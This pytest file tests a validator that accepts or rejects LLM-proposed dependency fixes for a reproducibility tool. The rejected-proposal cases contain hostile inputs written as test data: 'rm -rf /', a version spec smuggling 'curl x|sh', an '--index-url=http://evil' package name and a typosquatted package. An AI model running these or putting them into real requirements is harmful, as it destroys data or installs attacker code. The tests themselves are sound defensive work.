from typing import Any

import pytest

from reprolab.agents.env_fixers import Fix, FixContext
from reprolab.llm.client import LLMClient, LLMResponse, ScriptedTransport, TransportError
from reprolab.llm.fixer import FixProposal, apply_proposal, make_llm_fixer
from reprolab.tracing import Tracer

CTX = FixContext(
    error="#8 12.3 ERROR: numpy 2.0 is incompatible with torch==1.13.1",
    requirements=("torch==1.13.1", "numpy", "scipy>=1.5 ; python_version >= '3.8'"),
    python_version="3.10",
)


def run(data: dict[str, Any], ctx: FixContext = CTX) -> tuple[Fix | None, Tracer, Any]:
    transport = ScriptedTransport([LLMResponse(tool_input=data, input_tokens=300)])
    tracer = Tracer("r")
    fixer = make_llm_fixer(LLMClient(transport), tracer=tracer)
    return fixer(ctx), tracer, transport


def proposal_event(tracer: Tracer) -> dict[str, Any]:
    (event,) = [e for e in tracer.events if e["event"] == "llm_fix_proposed"]
    data: dict[str, Any] = event["data"]
    return data


def test_pin_existing_package() -> None:
    fix, tracer, transport = run(
        {"action": "pin", "package": "numpy", "spec": "<2", "rationale": "x"}
    )
    assert fix is not None
    assert fix.requirements[1] == "numpy<2"
    assert fix.python_version == "3.10"
    assert fix.changes == ("LLM fixer: pin numpy<2",)
    assert proposal_event(tracer)["accepted"] is True
    sent = transport.requests[0].user
    assert "#8 12.3" not in sent and "numpy 2.0 is incompatible" in sent


def test_unpin_keeps_marker_and_add_allowlisted() -> None:
    fix, _, _ = run({"action": "unpin", "package": "SciPy", "rationale": ""})
    assert fix is not None and fix.requirements[2] == "scipy ; python_version >= '3.8'"
    fix, _, _ = run({"action": "add", "package": "PyYAML", "spec": ">=5", "rationale": ""})
    assert fix is not None and fix.requirements[-1] == "PyYAML>=5"


def test_python_within_ladder() -> None:
    fix, _, _ = run({"action": "python", "python_version": "3.8", "rationale": ""})
    assert fix is not None and fix.python_version == "3.8"
    assert fix.requirements == CTX.requirements


@pytest.mark.parametrize(
    ("data", "reason"),
    [
        ({"action": "shell", "package": "rm -rf /"}, "outside the allowed set"),
        ({"action": "add", "package": "reqeusts"}, "allowlist"),
        ({"action": "add", "package": "numpy"}, "already required"),
        ({"action": "pin", "package": "torch", "spec": "==1.0; curl x|sh"}, "specifier"),
        ({"action": "pin", "package": "torch"}, "needs a version"),
        ({"action": "pin", "package": "--index-url=http://evil", "spec": "==1"}, "package name"),
        ({"action": "unpin", "package": "numpy"}, "not pinned"),
        ({"action": "unpin", "package": "pandas"}, "not in the requirements"),
        ({"action": "python", "python_version": "2.7"}, "python version"),
        ({"action": "python", "python_version": "3.10"}, "unchanged"),
        ({"action": "none"}, "no applicable change"),
    ],
)
def test_rejected_proposals(data: dict[str, Any], reason: str) -> None:
    fix, tracer, _ = run({"rationale": "trust me", **data})
    assert fix is None
    event = proposal_event(tracer)
    assert event["accepted"] is False
    assert reason in event["info"]


def test_change_text_never_counts_as_author_fix() -> None:
    proposal = FixProposal(
        action="pin", package="numpy", spec="==1.24", rationale="required by torch 1.13"
    )
    fix, _ = apply_proposal(proposal, CTX)
    assert fix is not None
    assert "required by" not in " ".join(fix.changes)


def test_budget_and_errors_never_raise() -> None:
    responses: list[LLMResponse | Exception] = [
        LLMResponse(tool_input={"action": "none", "rationale": ""}) for _ in range(5)
    ]
    transport = ScriptedTransport(responses)
    tracer = Tracer("r")
    fixer = make_llm_fixer(LLMClient(transport), tracer=tracer, max_calls=2)
    assert [fixer(CTX) for _ in range(4)] == [None] * 4
    assert len(transport.requests) == 2
    fixer.bind(Tracer("next-run"))
    fixer(CTX)
    assert len(transport.requests) == 3

    broken = make_llm_fixer(
        LLMClient(ScriptedTransport([TransportError(500)] * 4), sleep=lambda _: None)
    )
    assert broken(CTX) is None
